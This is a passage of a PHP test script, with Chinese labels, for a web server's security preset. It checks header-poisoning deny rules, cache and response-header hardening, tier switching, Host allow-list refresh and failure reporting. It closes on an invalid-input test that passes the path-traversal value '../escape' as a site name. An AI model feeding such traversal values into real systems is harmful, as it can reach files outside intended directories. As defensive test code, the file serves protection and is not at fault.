		&& $chains['secpreset_poison_xfwdui_v1']['models']['acl_header']['val'] === '.*');
	preset_check('X-Original-Domain 域名覆盖污染头被拒绝',
		isset($chains['secpreset_poison_xorigdomain_v1'])
		&& $chains['secpreset_poison_xorigdomain_v1']['table'] === '!sec_preset_deny'
		&& $chains['secpreset_poison_xorigdomain_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_poison_xorigdomain_v1']['models']['acl_header']['header'] === 'X-Original-Domain'
		&& intval($chains['secpreset_poison_xorigdomain_v1']['models']['acl_header']['regex']) === 1
		&& intval($chains['secpreset_poison_xorigdomain_v1']['models']['acl_header']['nc']) === 1
		&& $chains['secpreset_poison_xorigdomain_v1']['models']['acl_header']['val'] === '.*');
	preset_check('X-Envoy-Original-Path 与 X-Original-Request-URI 覆盖污染头被拒绝',
		isset($chains['secpreset_poison_xenvoyorig_v1'], $chains['secpreset_poison_xorigrequri_v1'])
		&& $chains['secpreset_poison_xenvoyorig_v1']['table'] === '!sec_preset_deny'
		&& $chains['secpreset_poison_xenvoyorig_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_poison_xenvoyorig_v1']['models']['acl_header']['header'] === 'X-Envoy-Original-Path'
		&& intval($chains['secpreset_poison_xenvoyorig_v1']['models']['acl_header']['regex']) === 1
		&& intval($chains['secpreset_poison_xenvoyorig_v1']['models']['acl_header']['nc']) === 1
		&& $chains['secpreset_poison_xenvoyorig_v1']['models']['acl_header']['val'] === '.*'
		&& $chains['secpreset_poison_xorigrequri_v1']['table'] === '!sec_preset_deny'
		&& $chains['secpreset_poison_xorigrequri_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_poison_xorigrequri_v1']['models']['acl_header']['header'] === 'X-Original-Request-URI'
		&& intval($chains['secpreset_poison_xorigrequri_v1']['models']['acl_header']['regex']) === 1
		&& intval($chains['secpreset_poison_xorigrequri_v1']['models']['acl_header']['nc']) === 1
		&& $chains['secpreset_poison_xorigrequri_v1']['models']['acl_header']['val'] === '.*');
	preset_check('X-Forwarded-Method 方法覆盖污染头被拒绝',
		isset($chains['secpreset_poison_xfwdmethod_v1'])
		&& $chains['secpreset_poison_xfwdmethod_v1']['table'] === '!sec_preset_deny'
		&& $chains['secpreset_poison_xfwdmethod_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_poison_xfwdmethod_v1']['models']['acl_header']['header'] === 'X-Forwarded-Method'
		&& intval($chains['secpreset_poison_xfwdmethod_v1']['models']['acl_header']['regex']) === 1
		&& intval($chains['secpreset_poison_xfwdmethod_v1']['models']['acl_header']['nc']) === 1
		&& $chains['secpreset_poison_xfwdmethod_v1']['models']['acl_header']['val'] === '.*');
	preset_check('X-Forwarded-Context 与 X-Script-Name 前缀覆盖污染头被拒绝',
		isset($chains['secpreset_poison_xfwdcontext_v1'], $chains['secpreset_poison_xscriptname_v1'])
		&& $chains['secpreset_poison_xfwdcontext_v1']['table'] === '!sec_preset_deny'
		&& $chains['secpreset_poison_xfwdcontext_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_poison_xfwdcontext_v1']['models']['acl_header']['header'] === 'X-Forwarded-Context'
		&& intval($chains['secpreset_poison_xfwdcontext_v1']['models']['acl_header']['regex']) === 1
		&& $chains['secpreset_poison_xfwdcontext_v1']['models']['acl_header']['val'] === '.*'
		&& $chains['secpreset_poison_xscriptname_v1']['table'] === '!sec_preset_deny'
		&& $chains['secpreset_poison_xscriptname_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_poison_xscriptname_v1']['models']['acl_header']['header'] === 'X-Script-Name'
		&& intval($chains['secpreset_poison_xscriptname_v1']['models']['acl_header']['regex']) === 1
		&& $chains['secpreset_poison_xscriptname_v1']['models']['acl_header']['val'] === '.*');
	$cacheGuard = null;
	foreach ($GLOBALS['pf_calls'] as $call) {
		if ($call['method'] === 'addChain' && $call['args'][0] === 'BEGIN'
			&& isset($call['args'][1]['name']) && $call['args'][1]['name'] === 'secpreset_resp_nocache_v1') {
			$cacheGuard = $call['args'][2];
		}
	}
	preset_check('Set-Cookie 响应写入 nocache/nodiskcache 防缓存污染链',
		is_array($cacheGuard) && isset($cacheGuard['acl_header'], $cacheGuard['mark_response_flag'])
		&& $cacheGuard['acl_header']['header'] === 'Set-Cookie'
		&& intval($cacheGuard['acl_header']['regex']) === 1
		&& strpos($cacheGuard['mark_response_flag']['flagvalue'], 'nocache') !== false
		&& strpos($cacheGuard['mark_response_flag']['flagvalue'], 'nodiskcache') !== false);
	$reqCookieCache = isset($chains['secpreset_req_cookie_nocache_v1']) ? $chains['secpreset_req_cookie_nocache_v1'] : null;
	preset_check('携带 Cookie 的动态请求绕过共享缓存（静态资源除外）',
		is_array($reqCookieCache) && $reqCookieCache['table'] === '!sec_preset_limit'
		&& $reqCookieCache['arr']['action'] === 'continue'
		&& isset($reqCookieCache['models']['acl_header'], $reqCookieCache['models']['acl_file_ext'], $reqCookieCache['models']['mark_flag'])
		&& $reqCookieCache['models']['acl_header']['header'] === 'Cookie'
		&& intval($reqCookieCache['models']['acl_header']['regex']) === 1
		&& intval($reqCookieCache['models']['acl_file_ext']['revers']) === 1
		&& strpos($reqCookieCache['models']['acl_file_ext']['v'], 'css|js') !== false
		&& intval($reqCookieCache['models']['mark_flag']['no_cache']) === 1
		&& intval($reqCookieCache['models']['mark_flag']['no_disk_cache']) === 1);
	$reqAuthCache = isset($chains['secpreset_req_auth_nocache_v1']) ? $chains['secpreset_req_auth_nocache_v1'] : null;
	preset_check('携带 Authorization 的动态请求绕过共享缓存（静态资源除外）',
		is_array($reqAuthCache) && $reqAuthCache['table'] === '!sec_preset_limit'
		&& $reqAuthCache['arr']['action'] === 'continue'
		&& isset($reqAuthCache['models']['acl_header'], $reqAuthCache['models']['acl_file_ext'], $reqAuthCache['models']['mark_flag'])
		&& $reqAuthCache['models']['acl_header']['header'] === 'Authorization'
		&& intval($reqAuthCache['models']['acl_header']['regex']) === 1
		&& intval($reqAuthCache['models']['acl_file_ext']['revers']) === 1
		&& strpos($reqAuthCache['models']['acl_file_ext']['v'], 'css|js') !== false
		&& intval($reqAuthCache['models']['mark_flag']['no_cache']) === 1
		&& intval($reqAuthCache['models']['mark_flag']['no_disk_cache']) === 1);

	/* 新增：防国内屏蔽/抗劫持（HSTS + 隐藏指纹 + 安全响应头；无 SSL 时不强制跳转） */
	$respState = isset($GLOBALS['pf_state']['site1|response']['chains']['BEGIN'])
		? $GLOBALS['pf_state']['site1|response']['chains']['BEGIN'] : array();
	$hstsChain = isset($respState['secpreset_resp_hsts_v1']) ? $respState['secpreset_resp_hsts_v1'] : null;
	preset_check('响应链写入 Strict-Transport-Security 防明文劫持与 SSL 剥离',
		is_array($hstsChain) && $hstsChain['arr']['action'] === 'continue'
		&& isset($hstsChain['models']['mark_add_header'])
		&& $hstsChain['models']['mark_add_header']['attr'] === 'Strict-Transport-Security'
		&& strpos($hstsChain['models']['mark_add_header']['val'], 'max-age=31536000') !== false
		&& intval($hstsChain['models']['mark_add_header']['force']) === 0);
	$hardChain = isset($respState['secpreset_resp_hardening_v1']) ? $respState['secpreset_resp_hardening_v1'] : null;
	preset_check('响应链隐藏 Server/X-Powered-By 等应用指纹并补充安全响应头',
		is_array($hardChain) && $hardChain['arr']['action'] === 'continue'
		&& isset($hardChain['models']['mark_remove_header#server'], $hardChain['models']['mark_remove_header#xpowered'])
		&& $hardChain['models']['mark_remove_header#server']['attr'] === 'Server'
		&& $hardChain['models']['mark_remove_header#server']['val'] === '.*'
		&& $hardChain['models']['mark_remove_header#xpowered']['attr'] === 'X-Powered-By'
		&& $hardChain['models']['mark_remove_header#xpowered']['val'] === '.*'
		&& isset($hardChain['models']['mark_remove_header#aspnet'], $hardChain['models']['mark_remove_header#aspnetmvc'],
			$hardChain['models']['mark_remove_header#generator'], $hardChain['models']['mark_remove_header#runtime'])
		&& $hardChain['models']['mark_remove_header#aspnet']['attr'] === 'X-AspNet-Version'
		&& $hardChain['models']['mark_remove_header#aspnetmvc']['attr'] === 'X-AspNetMvc-Version'
		&& $hardChain['models']['mark_remove_header#generator']['attr'] === 'X-Generator'
		&& $hardChain['models']['mark_remove_header#runtime']['attr'] === 'X-Runtime'
		&& $hardChain['models']['mark_remove_header#aspnet']['val'] === '.*'
		&& $hardChain['models']['mark_remove_header#runtime']['val'] === '.*'
		&& isset($hardChain['models']['mark_add_header#nosniff'], $hardChain['models']['mark_add_header#referrer'])
		&& $hardChain['models']['mark_add_header#nosniff']['attr'] === 'X-Content-Type-Options'
		&& $hardChain['models']['mark_add_header#nosniff']['val'] === 'nosniff'
		&& $hardChain['models']['mark_add_header#referrer']['attr'] === 'Referrer-Policy'
		&& strpos($hardChain['models']['mark_add_header#referrer']['val'], 'strict-origin-when-cross-origin') !== false);
	preset_check('响应链补充 X-Frame-Options: SAMEORIGIN 防点击劫持',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_add_header#frame'])
		&& $hardChain['models']['mark_add_header#frame']['attr'] === 'X-Frame-Options'
		&& $hardChain['models']['mark_add_header#frame']['val'] === 'SAMEORIGIN'
		&& intval($hardChain['models']['mark_add_header#frame']['force']) === 0);
	preset_check('响应链补充 X-XSS-Protection: 0 / 跨域策略与剥离调试令牌头',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_add_header#xss'], $hardChain['models']['mark_add_header#crossdomain'])
		&& $hardChain['models']['mark_add_header#xss']['attr'] === 'X-XSS-Protection'
		&& $hardChain['models']['mark_add_header#xss']['val'] === '0'
		&& $hardChain['models']['mark_add_header#crossdomain']['attr'] === 'X-Permitted-Cross-Domain-Policies'
		&& $hardChain['models']['mark_add_header#crossdomain']['val'] === 'none'
		&& isset($hardChain['models']['mark_remove_header#xdebugtoken'], $hardChain['models']['mark_remove_header#xdebugtokenlink'])
		&& $hardChain['models']['mark_remove_header#xdebugtoken']['attr'] === 'X-Debug-Token'
		&& $hardChain['models']['mark_remove_header#xdebugtokenlink']['attr'] === 'X-Debug-Token-Link');
	preset_check('响应链补充 Permissions-Policy 限制敏感浏览器能力',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_add_header#permissions'])
		&& $hardChain['models']['mark_add_header#permissions']['attr'] === 'Permissions-Policy'
		&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'geolocation=()') !== false
		&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'camera=()') !== false
		&& intval($hardChain['models']['mark_add_header#permissions']['force']) === 0);
	preset_check('响应链 Permissions-Policy 扩展禁用兴趣话题/归因/广告竞价与隐私令牌能力',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_add_header#permissions'])
		&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'interest-cohort=()') !== false
		&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'browsing-topics=()') !== false
		&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'attribution-reporting=()') !== false
		&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'join-ad-interest-group=()') !== false
		&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'run-ad-auction=()') !== false
		&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'private-state-token-issuance=()') !== false
		&& intval($hardChain['models']['mark_add_header#permissions']['force']) === 0);
	preset_check('响应链补充 CSP frame-ancestors 防点击劫持与页面嵌套劫持',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_add_header#csp'])
		&& $hardChain['models']['mark_add_header#csp']['attr'] === 'Content-Security-Policy'
		&& strpos($hardChain['models']['mark_add_header#csp']['val'], "frame-ancestors 'self'") !== false
		&& strpos($hardChain['models']['mark_add_header#csp']['val'], "base-uri 'self'") !== false
		&& intval($hardChain['models']['mark_add_header#csp']['force']) === 0);
	preset_check('响应链补充 Cross-Origin-Opener-Policy 隔离跨源窗口引用',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_add_header#coop'])
		&& $hardChain['models']['mark_add_header#coop']['attr'] === 'Cross-Origin-Opener-Policy'
		&& $hardChain['models']['mark_add_header#coop']['val'] === 'same-origin-allow-popups'
		&& intval($hardChain['models']['mark_add_header#coop']['force']) === 0);
	preset_check('响应链补充 X-DNS-Prefetch-Control: off 降低 DNS 预取泄露',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_add_header#dnsprefetch'])
		&& $hardChain['models']['mark_add_header#dnsprefetch']['attr'] === 'X-DNS-Prefetch-Control'
		&& $hardChain['models']['mark_add_header#dnsprefetch']['val'] === 'off'
		&& intval($hardChain['models']['mark_add_header#dnsprefetch']['force']) === 0);
	preset_check('响应链剥离后端主机/缓存/WordPress/Drupal 指纹头',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_remove_header#backendserver'], $hardChain['models']['mark_remove_header#servedby'],
			$hardChain['models']['mark_remove_header#varnish'], $hardChain['models']['mark_remove_header#drupalcache'],
			$hardChain['models']['mark_remove_header#pingback'])
		&& $hardChain['models']['mark_remove_header#backendserver']['attr'] === 'X-Backend-Server'
		&& $hardChain['models']['mark_remove_header#servedby']['attr'] === 'X-Served-By'
		&& $hardChain['models']['mark_remove_header#varnish']['attr'] === 'X-Varnish'
		&& $hardChain['models']['mark_remove_header#drupalcache']['attr'] === 'X-Drupal-Cache'
		&& $hardChain['models']['mark_remove_header#pingback']['attr'] === 'X-Pingback'
		&& $hardChain['models']['mark_remove_header#backendserver']['val'] === '.*'
		&& $hardChain['models']['mark_remove_header#pingback']['val'] === '.*');
	preset_check('响应链补充 Origin-Agent-Cluster 与 X-Download-Options',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_add_header#oac'], $hardChain['models']['mark_add_header#download'])
		&& $hardChain['models']['mark_add_header#oac']['attr'] === 'Origin-Agent-Cluster'
		&& $hardChain['models']['mark_add_header#oac']['val'] === '?1'
		&& $hardChain['models']['mark_add_header#download']['attr'] === 'X-Download-Options'
		&& $hardChain['models']['mark_add_header#download']['val'] === 'noopen'
		&& intval($hardChain['models']['mark_add_header#oac']['force']) === 0
		&& intval($hardChain['models']['mark_add_header#download']['force']) === 0);
	preset_check('响应链剥离 X-Cache/X-Cache-Lookup/X-Proxy-Cache/X-FastCGI-Cache 缓存拓扑头',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_remove_header#xcache'], $hardChain['models']['mark_remove_header#xcachelookup'],
			$hardChain['models']['mark_remove_header#proxycache'], $hardChain['models']['mark_remove_header#fastcgicache'])
		&& $hardChain['models']['mark_remove_header#xcache']['attr'] === 'X-Cache'
		&& $hardChain['models']['mark_remove_header#xcachelookup']['attr'] === 'X-Cache-Lookup'
		&& $hardChain['models']['mark_remove_header#proxycache']['attr'] === 'X-Proxy-Cache'
		&& $hardChain['models']['mark_remove_header#fastcgicache']['attr'] === 'X-FastCGI-Cache'
		&& $hardChain['models']['mark_remove_header#xcache']['val'] === '.*');
	preset_check('响应链剥离 X-Cache-Status/X-Cache-Key/X-Cache-Hits/X-Upstream/X-Upstream-Addr 拓扑头',
		is_array($hardChain)
		&& isset($hardChain['models']['mark_remove_header#xcachestatus'], $hardChain['models']['mark_remove_header#xcachekey'],
			$hardChain['models']['mark_remove_header#xcachehits'], $hardChain['models']['mark_remove_header#xupstream'],
			$hardChain['models']['mark_remove_header#xupstreamaddr'])
		&& $hardChain['models']['mark_remove_header#xcachestatus']['attr'] === 'X-Cache-Status'
		&& $hardChain['models']['mark_remove_header#xcachekey']['attr'] === 'X-Cache-Key'
		&& $hardChain['models']['mark_remove_header#xcachehits']['attr'] === 'X-Cache-Hits'
		&& $hardChain['models']['mark_remove_header#xupstream']['attr'] === 'X-Upstream'
		&& $hardChain['models']['mark_remove_header#xupstreamaddr']['attr'] === 'X-Upstream-Addr'
		&& $hardChain['models']['mark_remove_header#xcachestatus']['val'] === '.*');
	preset_check('未启用 SSL 端口时不写入 HTTP→HTTPS 强制跳转链',
		!isset($GLOBALS['pf_state']['site1']['chains']['BEGIN']['secpreset_https_redirect_v1']));
	preset_check('首次应用写入预设版本标记用于后续升级迁移',
		isset($GLOBALS['pf_state']['site1']['chains']['!sec_preset_meta']['secpreset_version_v1']));
	$fpMeta = method_exists($api, 'rulesMetaName') ? strval($api->rulesMetaName()) : '';
	preset_check('预设版本号固定为 V1 且写入规则内容指纹',
		$fpMeta !== '' && strpos($fpMeta, 'secpreset_rules_') === 0
		&& isset($GLOBALS['pf_state']['site1']['chains']['!sec_preset_meta']['secpreset_version_v1'])
		&& isset($GLOBALS['pf_state']['site1']['chains']['!sec_preset_meta'][$fpMeta]));

	$syncCalls = 0;
	foreach ($GLOBALS['pf_apicalls'] as $a) {
		if ($a[0] === 'vhost' && $a[1] === 'updateVhostSyncseq' && $a[2] === array('site1')) {
			++$syncCalls;
		}
	}
	preset_check('首次应用仅触发一次站点同步', $syncCalls === 1);

	/* ── 幂等重复应用 ── */
	$callsBefore = count($GLOBALS['pf_calls']);
	$GLOBALS['pf_apicalls'] = array();
	$res2 = $api->applyToVhost('site1', 'strict');
	preset_check('重复应用成功且 changed=false', is_array($res2) && !empty($res2['ok']) && empty($res2['changed']));
	preset_check('重复应用 17 项全部 skipped',
		isset($res2['features']) && count(array_keys($res2['features'], 'skipped', true)) === 17);
	$newAdds = 0;
	for ($i = $callsBefore; $i < count($GLOBALS['pf_calls']); ++$i) {
		if ($GLOBALS['pf_calls'][$i]['method'] === 'addChain') {
			++$newAdds;
		}
	}
	preset_check('重复应用零新增写链', $newAdds === 0);
	preset_check('重复应用零同步触发', count($GLOBALS['pf_apicalls']) === 0);

	/* ── 档位切换：balanced → strict → strict（幂等）→ balanced ── */
	$GLOBALS['pf_state'] = array();
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$mb = $api->applyToVhost('sitemode', 'balanced');
	preset_check('均衡档首次应用 16 项 applied',
		is_array($mb) && !empty($mb['ok']) && !empty($mb['changed'])
		&& count($mb['features']) === 16
		&& count(array_keys($mb['features'], 'applied', true)) === 16);
	$state = $GLOBALS['pf_state']['sitemode']['chains'];
	preset_check('均衡档防 CC/IP 频控/参数上限使用均衡阈值且不写备份后缀链',
		intval($state['!anticc']['!anticc']['models']['mark_anti_cc']['request']) === 50
		&& intval($state['!sec_preset_limit']['secpreset_ip_rate_v1']['models']['acl_ip_rate']['request']) === 1200
		&& intval($state['!sec_preset_limit']['secpreset_param_count_v1']['models']['mark_param_count']['max_count']) === 256
		&& !isset($state['!sec_preset_deny']['secpreset_backup_v1'])
		&& isset($state['!sec_preset_meta']['secpreset_mode_balanced_v1'])
		&& !isset($state['!sec_preset_meta']['secpreset_mode_strict_v1']));

	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$ms = $api->applyToVhost('sitemode', 'strict');
	$state = $GLOBALS['pf_state']['sitemode']['chains'];
	preset_check('均衡→严格升级成功且 changed=true',
		is_array($ms) && !empty($ms['ok']) && !empty($ms['changed']));
	preset_check('均衡→严格升级 5 项更新/新增 + 12 项 skipped',
		isset($ms['features']['anticc'], $ms['features']['upload'], $ms['features']['ip_rate'], $ms['features']['backup'], $ms['features']['param_guard'])
		&& $ms['features']['anticc'] === 'applied'
		&& $ms['features']['upload'] === 'applied'
		&& $ms['features']['ip_rate'] === 'applied'
		&& $ms['features']['backup'] === 'applied'
		&& $ms['features']['param_guard'] === 'applied'
		&& $ms['features']['exploit_guard'] === 'skipped'
		&& count(array_keys($ms['features'], 'skipped', true)) === 12);
	$strictUpload = isset($state['!anti_up_inject']['secpreset_upload_v1'])
		? $state['!anti_up_inject']['secpreset_upload_v1']['models']['mark_post_file']['filename'] : '';
	preset_check('严格档阈值/上传后缀/备份链/参数上限实际更新到访问控制链',
		intval($state['!anticc']['!anticc']['models']['mark_anti_cc']['request']) === 20
		&& intval($state['!sec_preset_limit']['secpreset_ip_rate_v1']['models']['acl_ip_rate']['request']) === 600
		&& intval($state['!sec_preset_limit']['secpreset_param_count_v1']['models']['mark_param_count']['max_count']) === 128
		&& strpos($strictUpload, 'php3') !== false
		&& isset($state['!sec_preset_deny']['secpreset_backup_v1'])
		&& isset($state['!sec_preset_meta']['secpreset_mode_strict_v1'])
		&& !isset($state['!sec_preset_meta']['secpreset_mode_balanced_v1']));
	$editMethods = array();
	foreach ($GLOBALS['pf_calls'] as $call) {
		if ($call['method'] === 'editChain') {
			$editMethods[] = $call['args'][0] . ':' . (isset($call['args'][1]['name']) ? $call['args'][1]['name'] : '');
		}
	}
	preset_check('档位升级通过 editChain 原子更新既有预设链',
		in_array('!anticc:!anticc', $editMethods, true)
		&& in_array('!anti_up_inject:secpreset_upload_v1', $editMethods, true)
		&& in_array('!sec_preset_limit:secpreset_ip_rate_v1', $editMethods, true)
		&& in_array('!sec_preset_limit:secpreset_param_count_v1', $editMethods, true));

	/* 升级后重复严格：不写不删不同步 */
	$callsBefore = count($GLOBALS['pf_calls']);
	$GLOBALS['pf_apicalls'] = array();
	$ms2 = $api->applyToVhost('sitemode', 'strict');
	$writes = 0;
	for ($i = $callsBefore; $i < count($GLOBALS['pf_calls']); ++$i) {
		if (in_array($GLOBALS['pf_calls'][$i]['method'], array('addChain', 'editChain', 'delChainByName'), true)) {
			++$writes;
		}
	}
	preset_check('升级后重复严格应用零写入/零同步且 17 项 skipped',
		is_array($ms2) && !empty($ms2['ok']) && empty($ms2['changed'])
		&& count(array_keys($ms2['features'], 'skipped', true)) === 17
		&& $writes === 0 && count($GLOBALS['pf_apicalls']) === 0);

	/* 严格→均衡降级：阈值回落、备份后缀链清理、标记切换 */
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$md = $api->applyToVhost('sitemode', 'balanced');
	$state = $GLOBALS['pf_state']['sitemode']['chains'];
	$balUpload = isset($state['!anti_up_inject']['secpreset_upload_v1'])
		? $state['!anti_up_inject']['secpreset_upload_v1']['models']['mark_post_file']['filename'] : '';
	preset_check('严格→均衡降级更新阈值与上传后缀并清理备份后缀链',
		is_array($md) && !empty($md['ok']) && !empty($md['changed'])
		&& count($md['features']) === 16
		&& intval($state['!anticc']['!anticc']['models']['mark_anti_cc']['request']) === 50
		&& intval($state['!anticc']['secpreset_cc_pathinfo_v1']['models']['mark_anti_cc']['request']) === 50
		&& intval($state['!sec_preset_limit']['secpreset_ip_rate_v1']['models']['acl_ip_rate']['request']) === 1200
		&& intval($state['!sec_preset_limit']['secpreset_param_count_v1']['models']['mark_param_count']['max_count']) === 256
		&& strpos($balUpload, 'php3') === false
		&& !isset($state['!sec_preset_deny']['secpreset_backup_v1'])
		&& isset($state['!sec_preset_meta']['secpreset_mode_balanced_v1'])
		&& !isset($state['!sec_preset_meta']['secpreset_mode_strict_v1']));
	$syncCount = 0;
	foreach ($GLOBALS['pf_apicalls'] as $a) {
		if ($a[0] === 'vhost' && $a[1] === 'updateVhostSyncseq') {
			++$syncCount;
		}
	}
	preset_check('档位切换触发一次站点同步', $syncCount === 1);

	/* ── 域名绑定变化刷新 Host 白名单 ── */
	$GLOBALS['pf_state'] = array();
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$GLOBALS['pf_setting_mode'] = 'strict';
	$GLOBALS['pf_domains'] = array(array('name' => 'new.example.com'), array('name' => '*.sub.example.com'));
	$rh = $api->refreshHostGuard('sitehost');
	$rstate = $GLOBALS['pf_state']['sitehost']['chains'];
	preset_check('域名变更刷新 Host 白名单新增链并同步',
		is_array($rh) && !empty($rh['ok']) && !empty($rh['changed'])
		&& isset($rstate['!sec_preset_deny']['secpreset_host_guard_v1'])
		&& strpos($rstate['!sec_preset_deny']['secpreset_host_guard_v1']['models']['acl_header']['val'], 'new\.example\.com') !== false
		&& strpos($rstate['!sec_preset_deny']['secpreset_host_guard_v1']['models']['acl_header']['val'], 'sub\.example\.com') !== false
		&& isset($rstate['!sec_preset_deny']['secpreset_poison_xfwdhost_v1'])
		&& strpos($rstate['!sec_preset_deny']['secpreset_poison_xfwdhost_v1']['models']['acl_header#allow']['val'], 'new\.example\.com') !== false
		&& isset($GLOBALS['pf_state']['sitehost']['chains']['BEGIN']['!sec_preset_deny'])
		&& count($GLOBALS['pf_apicalls']) === 1);

	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$GLOBALS['pf_state']['sitehost']['fail_list'] = true;
	foreach (array('refreshHostGuard', 'applyToVhost') as $method) {
		$GLOBALS['pf_calls'] = array();
		$failed = $api->$method('sitehost');
		preset_check($method . ' 表列表读取失败不写入、不同步',
			!$failed['ok'] && !$failed['changed'] && !empty($failed['errors'])
			&& array_column($GLOBALS['pf_calls'], 'method') === array('listTable') && !$GLOBALS['pf_apicalls']);
	}
	unset($GLOBALS['pf_state']['sitehost']['fail_list']);
	$GLOBALS['pf_domains'] = false;
	foreach (array('refreshHostGuard', 'applyToVhost') as $method) {
		$failed = $api->$method('sitehost');
		preset_check($method . ' 域名读取失败保留已有防护且不下发',
			!$failed['ok'] && !$failed['changed'] && !empty($failed['errors'])
			&& $GLOBALS['pf_state']['sitehost']['chains'] === $rstate && !$GLOBALS['pf_apicalls']);
	}
	$GLOBALS['pf_domains'] = array();
	for ($i = 0; $i < 200; ++$i) {
		$GLOBALS['pf_domains'][] = array('name' => 'h' . $i . '.example.com');
	}
	$GLOBALS['pf_domains'][] = array('name' => 'H199.EXAMPLE.COM');
	$patternMethod = new ReflectionMethod($api, 'hostAllowPattern');
	$patternMethod->setAccessible(true);
	preset_check('200 个唯一域名加重复项仍生成完整规则', preg_match('/' . $patternMethod->invoke($api, 'sitehost') . '/', 'h199.example.com') === 1);
	$GLOBALS['pf_domains'][] = array('name' => 'extra.example.com');
	foreach (array('refreshHostGuard', 'applyToVhost') as $method) {
		$failed = $api->$method('sitehost');
		preset_check($method . ' 域名超限时保留防护、不下发', !$failed['ok'] && !$failed['changed']
			&& $GLOBALS['pf_state']['sitehost']['chains'] === $rstate && !$GLOBALS['pf_apicalls']);
	}
	$GLOBALS['pf_domains'] = array(array('name'=>'only.example.com'), array('name'=>null));
	foreach (array('refreshHostGuard', 'applyToVhost') as $method) {
		$failed = $api->$method('sitehost');
		preset_check($method . ' 域名记录不完整时禁止部分下发', !$failed['ok'] && !$failed['changed']
			&& $GLOBALS['pf_state']['sitehost']['chains'] === $rstate && !$GLOBALS['pf_apicalls']);
	}
	$GLOBALS['pf_domains'] = array(array('name' => 'only.example.com'));
	$rh2 = $api->refreshHostGuard('sitehost');
	$rstate = $GLOBALS['pf_state']['sitehost']['chains'];
	$hasEdit = false;
	foreach ($GLOBALS['pf_calls'] as $call) {
		if ($call['method'] === 'editChain') {
			$hasEdit = true;
		}
	}
	preset_check('域名变化通过 editChain 更新 Host 白名单',
		is_array($rh2) && !empty($rh2['ok']) && !empty($rh2['changed']) && $hasEdit
		&& strpos($rstate['!sec_preset_deny']['secpreset_host_guard_v1']['models']['acl_header']['val'], 'only\.example\.com') !== false
		&& count($GLOBALS['pf_apicalls']) === 1);

	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$GLOBALS['pf_domains'] = array(array('name' => '*'));
	$rh3 = $api->refreshHostGuard('sitehost');
	$rstate = $GLOBALS['pf_state']['sitehost']['chains'];
	preset_check('绑定通配域名后移除 Host 白名单避免误封',
		is_array($rh3) && !empty($rh3['ok']) && !empty($rh3['changed'])
		&& !isset($rstate['!sec_preset_deny']['secpreset_host_guard_v1'])
		&& !isset($rstate['!sec_preset_deny']['secpreset_poison_xfwdhost_v1'])
		&& count($GLOBALS['pf_apicalls']) === 1);

	$GLOBALS['pf_setting_mode'] = 'off';
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$GLOBALS['pf_cdn_mode'] = '';
	$rh4 = $api->refreshHostGuard('sitehost');
	preset_check('Web/CDN 预设均未启用时域名变更不写访问链',
		is_array($rh4) && !empty($rh4['skipped']) && empty($rh4['changed'])
		&& count($GLOBALS['pf_calls']) === 0 && count($GLOBALS['pf_apicalls']) === 0);
	$GLOBALS['pf_setting_mode'] = 'off';
	$GLOBALS['pf_cdn_mode'] = 'strict';
	$GLOBALS['pf_domains'] = array(array('name' => 'cdn.example.com'));
	$rh5 = $api->refreshHostGuard('sitehost');
	$rstate = $GLOBALS['pf_state']['sitehost']['chains'];
	preset_check('仅启用 CDN 预设时域名变更仍刷新 Host 白名单',
		is_array($rh5) && !empty($rh5['ok']) && !empty($rh5['changed'])
		&& strpos($rstate['!sec_preset_deny']['secpreset_host_guard_v1']['models']['acl_header']['val'], 'cdn\.example\.com') !== false
		&& isset($rstate['!sec_preset_deny']['secpreset_poison_xfwdhost_v1'])
		&& strpos($rstate['!sec_preset_deny']['secpreset_poison_xfwdhost_v1']['models']['acl_header#allow']['val'], 'cdn\.example\.com') !== false);
	$GLOBALS['pf_setting_mode'] = '';
	$GLOBALS['pf_cdn_mode'] = '';
	$GLOBALS['pf_domains'] = array(array('name' => 'example.com'), array('name' => 'www.example.com'));

	/* ── 部分失败如实报告 ── */
	$GLOBALS['pf_state'] = array();
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_state']['sitebad'] = array(
		'tables' => array(),
		'chains' => array(),
		'fail_tables' => array(),
		'fail_chains' => array('!anti_sql|secpreset_sql_v1'),
	);
	$resBad = $api->applyToVhost('sitebad', 'strict');
	preset_check('单功能写链失败时整体 ok=false',
		is_array($resBad) && empty($resBad['ok']));
	preset_check('失败项标记为 failed 且其余功能 applied',
		isset($resBad['features']['sql']) && $resBad['features']['sql'] === 'failed'
		&& $resBad['features']['anticc'] === 'applied');
	preset_check('失败结果携带错误详情',
		!empty($resBad['errors']) && stripos(implode(' ', $resBad['errors']), 'sql') !== false);

	/* ── 非法输入 ── */
	$r = $api->applyToVhost('../escape', 'strict');
